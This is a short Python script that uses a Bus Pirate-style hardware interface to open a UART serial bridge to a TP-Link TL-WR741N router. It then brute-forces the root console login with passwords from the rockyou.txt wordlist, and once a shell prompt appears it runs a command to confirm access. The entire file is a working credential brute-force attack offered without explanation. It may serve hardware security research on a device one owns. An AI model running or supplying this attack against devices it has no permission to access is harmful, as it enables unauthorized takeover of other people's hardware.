from bitpirate import BitPirate

bp = BitPirate("/dev/cu.rename_me")
bp.start()
bp.send("mode uart")
receive = bp.receive()
if 'Mode changed to UART' in receive:
  bp.send("config")

bp.send("17\n") # rx pin
bp.send("18\n") # tx pin
bp.send("115200\n") # baudrate
bp.send("8\n") # bits
bp.send("N\n") # parity
bp.send("1\n") # stop
bp.send("n\n") # inverted
bp.wait()
print("UART configured!\n")
print(bp.receive())

bp.send("read")
bp.wait()
bp.clear_echoes(2)

while 1:
  recv = bp.receive()
  if recv == []:
    continue

  print("\n".join(recv))

  if '+++ GE0 RX DMA ENABLE' in recv:
    bp.send("bridge")
    break

print("UART Bridge activated")

login = "root"
password = ""

with open("rockyou.txt", "r") as f:
  data = f.readlines()

print(f"Loaded {len(data)} passwords!")
pwd_idx = 0

while pwd_idx < len(data):

  recv = bp.receive()

  if recv == []:
    continue

  print("\n".join(recv))
  if 'TL-WR741N login:' in recv:
    bp.send(login)
    bp.wait(2)
    password = data[pwd_idx]
    pwd_idx += 1
    bp.send(password)
    bp.wait(3)
    
    isLogin = bp.receive()

    print("\n".join(isLogin))

    if '#' in isLogin:
      bp.send("cat /proc/version")
      bp.wait(5)
      print("\n".join(bp.receive()))
      break

print(f"\nBruteforce done!\nLogin: {login}\nPassword: {password}")
bp.stop()
